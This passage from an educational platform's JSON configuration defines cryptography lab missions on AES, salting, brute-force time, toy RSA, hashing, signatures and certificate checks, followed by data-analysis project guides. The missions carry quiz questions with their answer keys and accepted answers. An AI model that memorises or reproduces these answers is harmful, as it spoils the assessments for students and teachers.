        "RECEIVER key: **RM-2026**."
       ],
       [
        "sym.ok",
        true,
        "Click **🔓 DECRYPT**."
       ]
      ],
      "ok": "✅ Same key → the original message. <b>One key</b> for both sides."
     },
     {
      "t": "Try a wrong key",
      "sec": "symk",
      "tool": "sym",
      "say": "**Mission 3.** The hacker guesses **RM-2025** (only one character different).",
      "need": [
       [
        "sym.rkey",
        "RM-2025",
        "RECEIVER key: **RM-2025**."
       ],
       [
        "sym.opened",
        true,
        "Click **🔓 DECRYPT**."
       ]
      ],
      "q": "What does a key that is only ONE character wrong give?",
      "opts": [
       "The message with one wrong letter",
       "Unreadable rubbish",
       "The message, because it is close enough",
       "An error that shows the right key"
      ],
      "ans": 1,
      "bad": {
       "0": "Look at RESULT — is anything readable?",
       "2": "Close is not enough in cryptography."
      },
      "ok": "✅ A wrong key gives <b>unreadable</b> data — even if it is almost right."
     },
     {
      "t": "Count the 128-bit blocks",
      "sec": "blk",
      "tool": "sym",
      "say": "**Mission 4.** AES cuts data into **128-bit (16-byte)** blocks.",
      "need": [
       [
        "sym.mode",
        "block",
        "Choose **🧱 BLOCK · AES-GCM**."
       ],
       [
        "sym.msg",
        "Meet at the library at 4",
        "Keep the message **Meet at the library at 4**."
       ]
      ],
      "ask": [
       {
        "l": "Number of blocks",
        "accept": [
         "2"
        ]
       }
      ],
      "ok": "✅ 24 bytes → <b>2</b> blocks of 16 bytes."
     },
     {
      "t": "Think: add one character",
      "sec": "blk",
      "tool": "sym",
      "set": {
       "sym.msg": "Meet me at gate4"
      },
      "say": "**Mission 5. Think!** The message **Meet me at gate4** is exactly 16 bytes = **1 block**. Add **ONE** character (for example **!**) at the end.",
      "need": [
       [
        "sym.mode",
        "block",
        "Mode **🧱 BLOCK**."
       ],
       [
        "sym.bytes",
        17,
        "Add **one** character → **17** bytes."
       ]
      ],
      "ask": [
       {
        "l": "Blocks now",
        "accept": [
         "2"
        ]
       }
      ],
      "ok": "✅ <b>2</b> blocks: one extra byte needs a whole new block."
     },
     {
      "t": "Switch to a stream cipher",
      "sec": "blk",
      "tool": "sym",
      "say": "**Mission 6.** Ravi starts a **live video call**.",
      "need": [
       [
        "sym.mode",
        "stream",
        "Choose **🌊 STREAM · ChaCha20**."
       ]
      ],
      "q": "Why is a stream cipher used for the live call?",
      "opts": [
       "Data arrives continuously and is encrypted bit by bit",
       "Video files are always 128 bits",
       "Stream ciphers need no key",
       "It is slower and safer"
      ],
      "ans": 0,
      "bad": {
       "2": "Every cipher needs a key."
      },
      "ok": "✅ A stream cipher locks data <b>bit by bit</b> as it arrives."
     },
     {
      "t": "Name the block cipher mode",
      "sec": "blk",
      "tool": "sym",
      "say": "**Mission 7.** Switch back to the block cipher and read the CIPHER TYPE button.",
      "need": [
       [
        "sym.mode",
        "block",
        "Choose **🧱 BLOCK · AES-GCM**."
       ]
      ],
      "ask": [
       {
        "l": "Mode of operation",
        "accept": [
         "GCM",
         "AES-GCM"
        ]
       },
       {
        "l": "Bytes in one 128-bit block",
        "accept": [
         "16"
        ]
       }
      ],
      "ok": "✅ AES in <b>GCM</b> mode; 128 bits = <b>16</b> bytes."
     },
     {
      "t": "Send a file with your own key",
      "sec": "symk",
      "tool": "sym",
      "say": "**Mission 8.** Now choose **your own secret key** (at least 8 characters) and send **Shared file part 1** to Mona.",
      "need": [
       [
        "sym.key",
        {
         "ne": ""
        },
        "Type your own key in SENDER."
       ],
       [
        "sym.msg",
        "Shared file part 1",
        "Message: **Shared file part 1**."
       ],
       [
        "sym.sent",
        true,
        "**ENCRYPT & SEND**."
       ],
       [
        "sym.ok",
        true,
        "Decrypt with the **same** key at RECEIVER."
       ]
      ],
      "q": "Anyone who gets a copy of your key can…",
      "opts": [
       "only encrypt",
       "only decrypt",
       "both encrypt and decrypt — so keep it secret",
       "do nothing"
      ],
      "ans": 2,
      "ok": "✅ Like a house key: a copy can lock <b>and</b> unlock."
     }
    ]
   },
   "w16Salt": {
    "kind": "crypto",
    "title": "Password, Salt & Brute Force",
    "q": "How do salt, rounds and length stop attackers?",
    "guide": "cryptoW16",
    "icon": "🧂",
    "tag": "CRYPTO WORKBENCH · PASSWORD LAB",
    "h3": "Crypto Workbench — passwords to keys",
    "story": "Turn passwords into keys with a **KDF**, add **salt**, measure **brute force** times and count the **keys** a growing company needs.",
    "tools": [
     "kdf",
     "keyspace",
     "pairs"
    ],
    "missions": [
     {
      "t": "Same password, no salt",
      "sec": "kdf",
      "tool": "kdf",
      "say": "**Mission 1.** Ravi and Mona both choose **Sunny123**. First try **without** salt.",
      "need": [
       [
        "kdf.pwA",
        "Sunny123",
        "USER A password: **Sunny123**."
       ],
       [
        "kdf.pwB",
        "Sunny123",
        "USER B password: **Sunny123**."
       ],
       [
        "kdf.saltA",
        "",
        "Leave both SALT boxes **empty**."
       ],
       [
        "kdf.saltB",
        "",
        "USER B salt **empty** too."
       ],
       [
        "kdf.done",
        true,
        "Click **⚙️ DERIVE KEYS**."
       ]
      ],
      "q": "What do you notice?",
      "opts": [
       "The keys are different",
       "The keys are identical — cracking one cracks both",
       "No key is made",
       "Mona's key is longer"
      ],
      "ans": 1,
      "ok": "✅ Same password, no salt → <b>same key</b>. Dangerous!"
     },
     {
      "t": "Add a random salt to each user",
      "sec": "kdf",
      "tool": "kdf",
      "say": "**Mission 2.** Now give each user a **different random salt** (🎲).",
      "need": [
       [
        "kdf.saltA",
        {
         "ne": ""
        },
        "Click **🎲** for USER A."
       ],
       [
        "kdf.saltB",
        {
         "ne": ""
        },
        "Click **🎲** for USER B."
       ],
       [
        "kdf.done",
        true,
        "Click **⚙️ DERIVE KEYS** again."
       ],
       [
        "kdf.same",
        false,
        "Check COMPARE: **DIFFERENT KEYS**."
       ]
      ],
      "q": "Why are the keys now different?",
      "opts": [
       "The passwords changed",
       "A different salt was added to the same password",
       "The computer is random",
       "Salt makes the password shorter"
      ],
      "ans": 1,
      "ok": "✅ <b>Salt</b> = random data added to the password, so the same password never gives the same key."
     },
     {
      "t": "Run 100,000 rounds",
      "sec": "kdf",
      "tool": "kdf",
      "say": "**Mission 3.** PBKDF2 hashes the password many times. Choose **100,000 rounds**.",
      "need": [
       [
        "kdf.rounds",
        100000,
        "ROUNDS: **100,000**."
       ],
       [
        "kdf.done",
        true,
        "Click **⚙️ DERIVE KEYS** and watch the time."
       ]
      ],
      "q": "Why hash 100,000 times?",
      "opts": [
       "To make the key shorter",
       "Every single guess of an attacker becomes 100,000 times more work",
       "To remove the salt",
       "To make the file smaller"
      ],
      "ans": 1,
      "ok": "✅ Many rounds make <b>each guess slow</b> for the attacker, but only a moment for the real user."
     },
     {
      "t": "Crack time of 8 lowercase letters",
      "sec": "strong",
      "tool": "keyspace",
      "say": "**Mission 4.** An attacker tests **1 billion guesses per second**. Measure an **8-letter lowercase** password.",
      "need": [
       [
        "keyspace.kind",
        "pw",
        "Click **🔑 PASSWORD**."
       ],
       [
        "keyspace.set",
        26,
        "CHARACTER SET: **lowercase a-z (26)**."
       ],
       [
        "keyspace.len",
        8,
        "LENGTH: **8**."
       ],
       [
        "keyspace.speed",
        1000000000,
        "Speed: **1 billion / second**."
       ]
      ],
      "q": "How long until every guess is tried?",
      "opts": [
       "Minutes",
       "Thousands of years",
       "Exactly one day",
       "It can never be cracked"
      ],
      "ans": 0,
      "ok": "✅ Only minutes! Short, simple passwords fall fast."
     },
     {
      "t": "Crack time of 12 random characters",
      "sec": "strong",
      "tool": "keyspace",
      "say": "**Mission 5.** Now a **12-character random** password using **all keyboard symbols**.",
      "need": [
       [
        "keyspace.kind",
        "pw",
        "**🔑 PASSWORD**."
       ],
       [
        "keyspace.set",
        94,
        "CHARACTER SET: **all keyboard symbols (94)**."
       ],
       [
        "keyspace.len",
        12,
        "LENGTH: **12**."
       ],
       [
        "keyspace.speed",
        1000000000,
        "Speed: **1 billion / second**."
       ]
      ],
      "q": "What changed?",
      "opts": [
       "Almost nothing",
       "It now takes millions of years",
       "It is faster to crack",
       "It takes 12 minutes"
      ],
      "ans": 1,
      "ok": "✅ Long + random → <b>huge</b> number of guesses."
     },
     {
      "t": "The 3-digit bike lock",
      "sec": "strong",
      "tool": "keyspace",
      "say": "**Mission 6.** A bike lock has **3 digits**.",
      "need": [
       [
        "keyspace.kind",
        "pin",
        "Click **🔢 PIN**."
       ],
       [
        "keyspace.len",
        3,
        "LENGTH: **3**."
       ]
      ],
      "ask": [
       {
        "l": "Tries to open it for sure",
        "accept": [
         "1000",
         "1,000"
        ]
       }
      ],
      "ok": "✅ <b>1,000</b> tries. A 12-digit lock needs a trillion."
     },
     {
      "t": "Keys for 5 friends",
      "sec": "limits",
      "tool": "pairs",
      "say": "**Mission 7.** Every pair of friends needs its **own** symmetric key.",
      "need": [
       [
        "pairs.n",
        5,
        "Set NUMBER OF USERS to **5**."
       ]
      ],
      "ask": [
       {
        "l": "Symmetric keys needed",
        "accept": [
         "10"
        ]
       }
      ],
      "ok": "✅ 5 × 4 ÷ 2 = <b>10</b> keys — count the lines!"
     },
     {
      "t": "Keys for 100 employees",
      "sec": "limits",
      "tool": "pairs",
      "say": "**Mission 8.** The company grows to **100** employees.",
      "need": [
       [
        "pairs.n",
        100,
        "Set NUMBER OF USERS to **100** (use the slider)."
       ]
      ],
      "ask": [
       {
        "l": "Symmetric keys",
        "accept": [
         "4950",
         "4,950"
        ]
       },
       {
        "l": "Public-key pairs instead",
        "accept": [
         "100"
        ]
       }
      ],
      "ok": "✅ <b>4,950</b> secret keys vs <b>100</b> key pairs. That is why symmetric keys are shared using public key cryptography."
     }
    ]
   },
   "w17Rsa": {
    "kind": "crypto",
    "title": "RSA Key Pair Lab",
    "q": "How do a public and a private key work together?",
    "guide": "cryptoW17",
    "icon": "🗝️",
    "tag": "CRYPTO WORKBENCH · RSA",
    "h3": "Crypto Workbench — build a key pair",
    "story": "Build **Sara's RSA key pair** from two primes. **Omar** encrypts a number with her **public key**, and only her **private key** opens it. Then finish a **hybrid** chat with AES.",
    "tools": [
     "rsa",
     "sym"
    ],
    "missions": [
     {
      "t": "Make n from two primes",
      "sec": "pub",
      "tool": "rsa",
      "say": "**Mission 1.** RSA starts with two secret primes.",
      "need": [
       [
        "rsa.p",
        5,
        "Prime p: **5**."
       ],
       [
        "rsa.q",
        11,
        "Prime q: **11**."
       ]
      ],
      "ask": [
       {
        "l": "n = p × q",
        "accept": [
         "55"
        ]
       },
       {
        "l": "φ = (p−1)(q−1)",
        "accept": [
         "40"
        ]
       }
      ],
      "ok": "✅ n = <b>55</b>, φ = <b>40</b>."
     },
     {
      "t": "Make the public and private key",
      "sec": "pub",
      "tool": "rsa",
      "say": "**Mission 2.** Choose the public exponent.",
      "need": [
       [
        "rsa.e",
        3,
        "e: **3**."
       ]
      ],
      "ask": [
       {
        "l": "Public key (e, n)",
        "accept": [
         "(3,55)",
         "3,55",
         "3 55",
         "(3, 55)",
         "e=3,n=55",
         "(e=3,n=55)"
        ]
       },
       {
        "l": "Private d",
        "accept": [
         "27"
        ]
       }
      ],
      "ok": "✅ Public key <b>(3, 55)</b> · private key <b>(27, 55)</b>. 3 × 27 = 81 = 2 × 40 + 1."
     },
     {
      "t": "Omar encrypts with Sara's public key",
      "sec": "pub",
      "tool": "rsa",
      "say": "**Mission 3.** Omar sends the secret number **9**.",
      "need": [
       [
        "rsa.m",
        9,
        "Message m: **9**."
       ],
       [
        "rsa.encWith",
        "public",
        "Encrypt with **Sara's PUBLIC key**."
       ],
       [
        "rsa.c",
        {
         "min": 0
        },
        "Click **🔒 ENCRYPT**."
       ]
      ],
      "ask": [
       {
        "l": "Ciphertext c",
        "accept": [
         "14"
        ]
       }
      ],
      "ok": "✅ 9³ mod 55 = <b>14</b>. The hacker sees only 14."
     },
     {
      "t": "Sara decrypts with her private key",
      "sec": "pub",
      "tool": "rsa",
      "say": "**Mission 4.** Sara decrypts the ciphertext.",
      "need": [
       [
        "rsa.decWith",
        "private",
        "Decrypt with **Sara's PRIVATE key**."
       ],
       [
        "rsa.good",
        true,
        "Click **🔓 DECRYPT** — the result must be **9**."
       ]
      ],
      "ok": "✅ 14²⁷ mod 55 = <b>9</b>. Only the private key brings the message back."
     },
     {
      "t": "Try the public key to decrypt",
      "sec": "pub",
      "tool": "rsa",
      "say": "**Mission 5.** The hacker has the public key too. Can it decrypt?",
      "need": [
       [
        "rsa.decWith",
        "public",
        "Decrypt with **Sara's PUBLIC key**."
       ],
       [
        "rsa.out",
        {
         "min": 0
        },
        "Click **🔓 DECRYPT**."
       ]
      ],
      "q": "What happened?",
      "opts": [
       "It gave 9 — the public key works too",
       "It gave a wrong number — the public key cannot decrypt",
       "The tool crashed",
       "It showed the private key"
      ],
      "ans": 1,
      "ok": "✅ The <b>public key encrypts</b>; only the <b>private key decrypts</b>."
     },
     {
      "t": "Build a new key pair yourself",
      "sec": "pub",
      "tool": "rsa",
      "say": "**Mission 6. Think!** Make a new pair with **p = 7**, **q = 13**, **e = 5**.",
      "need": [
       [
        "rsa.p",
        7,
        "p: **7**."
       ],
       [
        "rsa.q",
        13,
        "q: **13**."
       ],
       [
        "rsa.e",
        5,
        "e: **5**."
       ]
      ],
      "ask": [
       {
        "l": "n",
        "accept": [
         "91"
        ]
       },
       {
        "l": "Private d",
        "accept": [
         "29"
        ]
       }
      ],
      "ok": "✅ n = <b>91</b>, φ = 72, d = <b>29</b> (5 × 29 = 145 = 2 × 72 + 1)."
     },
     {
      "t": "Send and open with the new pair",
      "sec": "pub",
      "tool": "rsa",
      "say": "**Mission 7.** With the new pair, Omar sends **42**.",
      "need": [
       [
        "rsa.n",
        91,
        "Keep the pair p = 7, q = 13, e = 5."
       ],
       [
        "rsa.m",
        42,
        "Message: **42**."
       ],
       [
        "rsa.encWith",
        "public",
        "Encrypt with the **PUBLIC** key."
       ],
       [
        "rsa.decWith",
        "private",
        "Decrypt with the **PRIVATE** key."
       ],
       [
        "rsa.good",
        true,
        "ENCRYPT, then DECRYPT → **42**."
       ]
      ],
      "ask": [
       {
        "l": "What the hacker saw (c)",
        "accept": [
         "35"
        ]
       }
      ],
      "ok": "✅ 42 → <b>35</b> → 42."
     },
     {
      "t": "Finish the hybrid chat with AES",
      "sec": "svsa",
      "tool": "sym",
      "say": "**Mission 8.** RSA safely delivered the AES **session key 42** to the server. Now the chat switches to fast AES.",
      "need": [
       [
        "sym.key",
        "42",
        "SENDER key: **42**."
       ],
       [
        "sym.msg",
        {
         "ne": ""
        },
        "Type any chat message."
       ],
       [
        "sym.sent",
        true,
        "**ENCRYPT & SEND**."
       ],
       [
        "sym.ok",
        true,
        "RECEIVER key **42** → **DECRYPT**."
       ]
      ],
      "q": "Why switch from RSA to AES for the chat data?",
      "opts": [
       "AES is fast for lots of data; RSA only shared the key",
       "RSA cannot encrypt anything",
       "AES needs no key",
       "AES is asymmetric"
      ],
      "ans": 0,
      "ok": "✅ <b>Hybrid encryption</b>: RSA shares the key, AES protects the data quickly."
     }
    ]
   },
   "w17Sign": {
    "kind": "crypto",
    "title": "Hash, Sign & Certify",
    "q": "How do hashes, signatures and certificates build trust?",
    "guide": "cryptoW17",
    "icon": "🧮",
    "tag": "CRYPTO WORKBENCH · TRUST TOOLS",
    "h3": "Crypto Workbench — trust tools",
    "story": "Use **SHA-256**, sign Ali's **invoice**, catch an **attacker** who changes it, and check website **certificates** like a browser.",
    "tools": [
     "hash",
     "sign",
     "cert"
    ],
    "missions": [
     {
      "t": "Hash hello and Hello",
      "sec": "hash",
      "tool": "hash",
      "set": {
       "hash.a": "hello",
       "hash.b": "Hello"
      },
      "say": "**Mission 1.** DATA A is **hello**, DATA B is **Hello** (only one capital letter is different).",
      "need": [
       [
        "hash.ha",
        {
         "ne": ""
        },
        "Look at both hashes."
       ]
      ],
      "ask": [
       {
        "l": "Hex characters in one hash",
        "accept": [
         "64"
        ]
       },
       {
        "l": "How many differ?",
        "accept": [
         "61"
        ]
       }
      ],
      "ok": "✅ A tiny change → a completely different hash (61 of 64 characters changed)."
     },
     {
      "t": "Check a genuine download",
      "sec": "hash",
      "tool": "hash",
      "set": {
       "hash.a": "Setup v2.4 · AlRowad Tools · build 7731",
       "hash.b": ""
      },
      "say": "**Mission 2.** DATA A is the file the company published. Type exactly the same text in **DATA B** (your download).",
      "need": [
       [
        "hash.b",
        {
         "ne": ""
        },
        "Type the downloaded file text in **DATA B**: **Setup v2.4 · AlRowad Tools · build 7731**."
       ],
       [
        "hash.match",
        true,
        "Make the hashes **MATCH**."
       ]
      ],
      "q": "The hashes match. What does that mean?",
      "opts": [
       "The file is genuine",
       "The file was changed",
       "The file is encrypted",
       "The file is a virus"
      ],
      "ans": 0,
      "ok": "✅ A <b>match</b> means the file is genuine."
     },
     {
      "t": "Detect a changed download",
      "sec": "hash",
      "tool": "hash",
      "say": "**Mission 3.** An attacker changes **one** character of the download. Do it yourself in **DATA B**.",
      "need": [
       [
        "hash.b",
        {
         "has": "Setup"
        },
        "Keep the text in DATA B …"
       ],
       [
        "hash.match",
        false,
        "… but change **one** character so the hashes **MISMATCH**."
       ]
      ],
      "q": "Can you get the original file back from its hash?",
      "opts": [
       "Yes, a hash can be decrypted",
       "No — a hash is one-way",
       "Yes, with the public key",
       "Only for short files"
      ],
      "ans": 1,
      "ok": "✅ SHA-256 is <b>one-way</b>: it only checks integrity."
     },
     {
      "t": "Sign and verify Ali's invoice",
      "sec": "sig",
      "tool": "sign",
      "say": "**Mission 4.** Ali signs his invoice and the bank checks it.",
      "need": [
       [
        "sign.msg",
        "Invoice 1042: pay 500 SAR",
        "Invoice: **Invoice 1042: pay 500 SAR**."
       ],
       [
        "sign.skey",
        "ali-private",
        "SIGN WITH **Ali's PRIVATE key**."
       ],
       [
        "sign.signed",
        true,
        "Click **✍️ SIGN & SEND**."
       ],
       [
        "sign.okey",
        "ali-public",
        "Bank: open with **Ali's PUBLIC key**."
       ],
       [
        "sign.result",
        "VALID",
        "Click **🔍 VERIFY** → **VALID**."
       ]
      ],
      "ok": "✅ Both hashes match: the invoice is <b>genuine and unchanged</b>."
     },
     {
      "t": "Catch the attacker who changes the invoice",
      "sec": "sig",
      "tool": "sign",
      "say": "**Mission 5.** The attacker changes the amount on the way.",
      "need": [
       [
        "sign.signed",
        true,
        "Ali's invoice is signed and sent."
       ],
       [
        "sign.tamper",
        true,
        "Tick **🕵️ attacker changes the invoice**."
       ],
       [
        "sign.okey",
        "ali-public",
        "Open with **Ali's PUBLIC key**."
       ],
       [
        "sign.result",
        "INVALID",
        "**🔍 VERIFY** again."
       ]
      ],
      "q": "Why is it INVALID now?",
      "opts": [
       "The hash of the changed invoice no longer matches the signed hash",
       "The bank used the wrong computer",
       "Ali's key expired",
       "The invoice is too long"
      ],
      "ans": 0,
      "ok": "✅ Any change breaks the match: the signature protects <b>integrity</b>."
     },
     {
      "t": "Think: sign with the wrong key",
      "sec": "sig",
      "tool": "sign",
      "say": "**Mission 6. Think!** Untick the attacker. Now sign with **Ali's PUBLIC key** and verify.",
      "need": [
       [
        "sign.tamper",
        false,
        "Untick the attacker box."
       ],
       [
        "sign.skey",
        "ali-public",
        "SIGN WITH **Ali's PUBLIC key**."
       ],
       [
        "sign.signed",
        true,
        "**✍️ SIGN & SEND**."
       ],
       [
        "sign.okey",
        "ali-public",
        "Open with **Ali's PUBLIC key**."
       ],
       [
        "sign.result",
        "INVALID",
        "**🔍 VERIFY**."
       ]
      ],
      "q": "Why must a signature be made with the PRIVATE key?",
      "opts": [
       "Because everyone has the public key, so anyone could fake it",
       "The public key is too short",
       "Private keys are faster",
       "It does not matter"
      ],
      "ans": 0,
      "ok": "✅ Only Ali has his <b>private key</b> — that is what proves it was him."
     },
     {
      "t": "Trust a valid shop certificate",
      "sec": "cert",
      "tool": "cert",
      "say": "**Mission 7.** Open **https://shop.example** and run all three checks like a browser.",
      "need": [
       [
        "cert.sel",
        "shop",
        "Click **https://shop.example**."
       ],
       [
        "cert.shop.sig",
        true,
        "Check **1 · CA signature**."
       ],
       [
        "cert.shop.dom",
        true,
        "Check **2 · Domain name**."
       ],
       [
        "cert.shop.exp",
        true,
        "Check **3 · Expiry date**."
       ],
       [
        "cert.shop.v",
        "trust",
        "All valid → **🔒 TRUST**."
       ]
      ],
      "ok": "✅ All three checks pass → the padlock appears and the encrypted session starts."
     },
     {
      "t": "Block the bad certificates",
      "sec": "cert",
      "tool": "cert",
      "say": "**Mission 8.** Check the other two websites and decide.",
      "need": [
       [
        "cert.bank.sig",
        true,
        "Run all 3 checks on the **bank** site …"
       ],
       [
        "cert.bank.dom",
        true,
        "… domain …"
       ],
       [
        "cert.bank.exp",
        true,
        "… expiry."
       ],
       [
        "cert.bank.v",
        "block",
        "Decide for the bank site."
       ],
       [
        "cert.portal.sig",
        true,
        "Run all 3 checks on the **portal** site …"
       ],
       [
        "cert.portal.dom",
        true,
        "… domain …"
       ],
       [
        "cert.portal.exp",
        true,
        "… expiry."
       ],
       [
        "cert.portal.v",
        "block",
        "Decide for the portal site."
       ]
      ],
      "q": "Which checks failed?",
      "opts": [
       "Bank site: domain name · portal: expiry date",
       "Both: CA signature",
       "Bank site: expiry · portal: domain",
       "None failed"
      ],
      "ans": 0,
      "ok": "✅ A fake domain and an expired certificate → <b>⛔ BLOCK</b> and show a warning."
     }
    ],
    "today": "2026-12-15",
    "certs": [
     {
      "id": "shop",
      "url": "https://shop.example",
      "cn": "shop.example",
      "issuer": "TrustSign Intermediate CA",
      "chain": [
       "TrustSign Root CA",
       "TrustSign Intermediate CA",
       "shop.example"
      ],
      "from": "2026-03-01",
      "to": "2027-03-01",
      "sig": true
     },
     {
      "id": "bank",
      "url": "https://alrowad-bank.login-check.net",
      "cn": "alrowad-bank.com",
      "issuer": "TrustSign Intermediate CA",
      "chain": [
       "TrustSign Root CA",
       "TrustSign Intermediate CA",
       "alrowad-bank.com"
      ],
      "from": "2026-06-01",
      "to": "2027-06-01",
      "sig": true
     },
     {
      "id": "portal",
      "url": "https://portal.school.example",
      "cn": "portal.school.example",
      "issuer": "TrustSign Intermediate CA",
      "chain": [
       "TrustSign Root CA",
       "TrustSign Intermediate CA",
       "portal.school.example"
      ],
      "from": "2024-09-01",
      "to": "2025-09-01",
      "sig": true
     }
    ]
   }
  }
 },
 "pbl": {
  "_help": "projectGuide: Step 3 suggestions per project (title must match the project list). courses: projects can be a list, \"cyberRoles\" or \"plannerList\" (all projectGuide titles A-Z).",
  "projectGuide": [
   {
    "title": "School Library Usage Analysis",
    "question": "How can borrowing and visit data help the library stock the right books and plan its services?",
    "problem": "The library records every book borrowed and returned, but nobody analyzes the records. Staff cannot easily see which books and categories are popular, when usage peaks, or which books are returned late, so buying and opening-hour decisions are based on guesses.",
    "objectives": [
     "Collect and organize borrowing, return and visit records into a clean Excel dataset.",
     "Analyze the data to find the most borrowed books, popular categories, monthly usage and overdue patterns.",
     "Build an interactive dashboard that shows library usage for the librarian."
    ],
    "client": "School librarian and library committee",
    "whoBenefits": "Students, teachers and library staff",
    "realLifeUse": "The librarian can buy more books in popular categories, send reminders for overdue books and plan staff for busy months."
   },
   {
    "title": "Hospital Patient Flow Analysis",
    "question": "How can arrival and discharge data show where patients wait and which departments are overloaded?",
    "problem": "The hospital records patient arrivals, departments and admission and discharge times, but does not study how patients move through the hospital. Long waits and crowded departments are noticed only after complaints.",
    "objectives": [
     "Collect and organize patient arrival, department and admission/discharge times into a clean dataset (no patient names).",
     "Analyze the data to find patient volume, waiting-time patterns, department workload and peak periods.",
     "Build an interactive dashboard that shows patient flow by department and time of day."
    ],
    "client": "Hospital management and department heads",
    "whoBenefits": "Patients, doctors, nurses and hospital managers",
    "realLifeUse": "Managers can add staff at peak periods, shorten waiting times and balance the workload between departments."
   },
   {
    "title": "Restaurant Sales Analysis",
    "question": "Which dishes and times bring the most revenue, and how can the restaurant use this to sell more?",
    "problem": "The restaurant records every sale but only looks at daily totals. The owner does not know which dishes sell best, which categories earn the most or when the restaurant is busiest.",
    "objectives": [
     "Collect and organize menu item, quantity, price, date and meal period data into a clean Excel dataset.",
     "Analyze the data to find best-selling dishes, revenue trends, peak hours and category performance.",
     "Build an interactive dashboard that shows restaurant sales by dish, category and time."
    ],
    "client": "Restaurant owner and manager",
    "whoBenefits": "Owner, kitchen staff, waiters and customers",
    "realLifeUse": "The manager can promote best sellers, remove weak items, plan ingredient orders and schedule staff for busy hours."
   },
   {
    "title": "School Attendance Analysis",
    "question": "How can attendance records reveal when and where students are most often absent?",
    "problem": "The school records daily attendance, but the data is not analyzed. Staff cannot see which classes or periods have frequent absences, so problems are noticed late.",
    "objectives": [
     "Collect and organize attendance dates, classes and status into a clean dataset (no student names).",
     "Analyze the data to find attendance rates, absence patterns, class comparisons and frequent absence periods.",
     "Build an interactive dashboard that shows attendance by class, day and month."
    ],
    "client": "School administration and class teachers",
    "whoBenefits": "Students, parents, teachers and the school",
    "realLifeUse": "Staff can follow up early with classes that have high absence, plan support and share clear attendance reports with parents."
   },
   {
    "title": "Cafeteria Food Sales Analysis",
    "question": "Which foods and meal periods drive cafeteria sales, and how can waste be reduced?",
    "problem": "The cafeteria records food sales but does not analyze them. Staff do not know which items are most popular or when demand peaks, so some food is wasted and other items run out.",
    "objectives": [
     "Collect and organize food item, quantity, price, date and meal period data into a clean dataset.",
     "Analyze the data to find popular foods, sales trends, peak periods and item performance.",
     "Build an interactive dashboard that shows cafeteria sales by item and time."
    ],
    "client": "Cafeteria manager",
    "whoBenefits": "Students, teachers and cafeteria staff",
    "realLifeUse": "The manager can prepare the right amounts, keep popular foods in stock, improve the menu and reduce waste."
   },
   {
    "title": "Store Customer Visits Analysis",
    "question": "How can customer visit data show when and where the store is busiest?",
    "problem": "The store counts customer visits but does not study them. Managers do not know the busiest days, hours or store areas, so staffing and layout decisions are guesses.",
    "objectives": [
     "Collect and organize visit dates, customer counts, store areas and visit times into a clean dataset.",
     "Analyze the data to find busy periods, visit trends and daily and weekly patterns.",
     "Build an interactive dashboard that shows customer visits by day, hour and store area."
    ],
    "client": "Store manager",
    "whoBenefits": "Customers, store staff and the owner",
    "realLifeUse": "The manager can schedule staff for busy periods, place products in busy areas and plan promotions on quiet days."
   },
   {
    "title": "School Canteen Sales Analysis",
    "question": "Which products sell best in the school canteen, and when is demand highest?",
    "problem": "The canteen sells many products every day, but sales are not analyzed. Staff do not know which products and meal periods bring the most sales, so stock and preparation are not well planned.",
    "objectives": [
     "Collect and organize product, quantity, price, date and meal period data into a clean dataset.",
     "Analyze the data to find best-selling products, daily sales, peak periods and product categories.",
     "Build an interactive dashboard that shows canteen sales by product and time."
    ],
    "client": "School canteen manager",
    "whoBenefits": "Students, canteen staff and the school",
    "realLifeUse": "The canteen can stock best sellers, prepare for peak breaks, offer healthier popular choices and reduce leftover food."
   },
   {
    "title": "Hospital Bed Occupancy Analysis",
    "question": "How can bed and ward data show when hospital beds are under or over used?",
    "problem": "The hospital records bed use and admission dates but does not analyze them. Managers cannot easily see which wards are full, which have free beds or when occupancy peaks.",
    "objectives": [
     "Collect and organize bed, ward, occupancy status and admission/discharge dates into a clean dataset.",
     "Analyze the data to find occupancy rates, ward utilization and peak occupancy periods.",
     "Build an interactive dashboard that shows bed occupancy by ward and date."
    ],
    "client": "Hospital bed management and administration",
    "whoBenefits": "Patients, nurses and hospital managers",
    "realLifeUse": "Managers can move patients or staff between wards, plan for busy periods and use beds more efficiently."
   },
   {
    "title": "Retail Store Sales Analysis",
    "question": "Which products and branches perform best, and how can the store use sales data to grow?",
    "problem": "The retail store records sales for many products and branches, but the data is not analyzed together. The owner cannot easily compare branches or see which products earn the most.",
    "objectives": [
     "Collect and organize product, quantity, price, branch and date data into a clean Excel dataset.",
     "Analyze the data to find product performance, branch comparisons, sales trends and revenue distribution.",
     "Build an interactive dashboard that shows sales by product, branch and month."
    ],
    "client": "Retail store owner and branch managers",
    "whoBenefits": "Owners, managers, staff and customers",
    "realLifeUse": "Managers can stock best sellers, support weaker branches and plan promotions at the right time."
   },
   {
    "title": "Supermarket Customer Purchase Analysis",
    "question": "What do customers buy together and when, and how can the supermarket use this to improve service?",
    "problem": "The supermarket records every purchase but does not study customer buying behavior. Managers do not know which products and categories customers buy most or how much they spend.",
    "objectives": [
     "Collect and organize product, quantity, category, purchase date and transaction value data into a clean dataset.",
     "Analyze the data to find popular products, shopping patterns and category performance.",
     "Build an interactive dashboard that shows customer purchases by product, category and time."
    ],
    "client": "Supermarket management",
    "whoBenefits": "Customers, managers and shelf-stocking staff",
    "realLifeUse": "The supermarket can arrange shelves smartly, plan offers on popular products and keep enough stock."
   },
   {
    "title": "Student Performance Analysis",
    "question": "How can assessment results show which subjects and groups need more support?",
    "problem": "The school records student results but does not compare them across subjects and grades. Teachers cannot easily see where scores are low or improving.",
    "objectives": [
     "Collect and organize student results, subjects, scores and grades into a clean dataset (no student names).",
     "Analyze the data to find average scores, subject performance, grade comparisons and improvement patterns.",
     "Build an interactive dashboard that shows performance by subject and grade."
    ],
    "client": "School academic leaders and subject teachers",
    "whoBenefits": "Students, teachers and parents",
    "realLifeUse": "Teachers can plan extra support for weaker subjects, share good practice from strong areas and track improvement over time."
   },
   {
    "title": "Hospital Appointment Analysis",
    "question": "How can appointment data show busy periods and reduce missed appointments?",
    "problem": "The hospital records appointments but does not analyze them. Some departments are overbooked, and many patients miss their appointments, which wastes time and slots.",
    "objectives": [
     "Collect and organize appointment dates, departments, types and attendance status into a clean dataset (no patient names).",
     "Analyze the data to find appointment volume, busy periods, department demand and missed appointments.",
     "Build an interactive dashboard that shows appointments by department, day and attendance status."
    ],
    "client": "Hospital appointments office and department managers",
    "whoBenefits": "Patients, doctors and reception staff",
    "realLifeUse": "The hospital can add slots in busy departments, send reminders to reduce no-shows and plan doctor schedules."
   },
   {
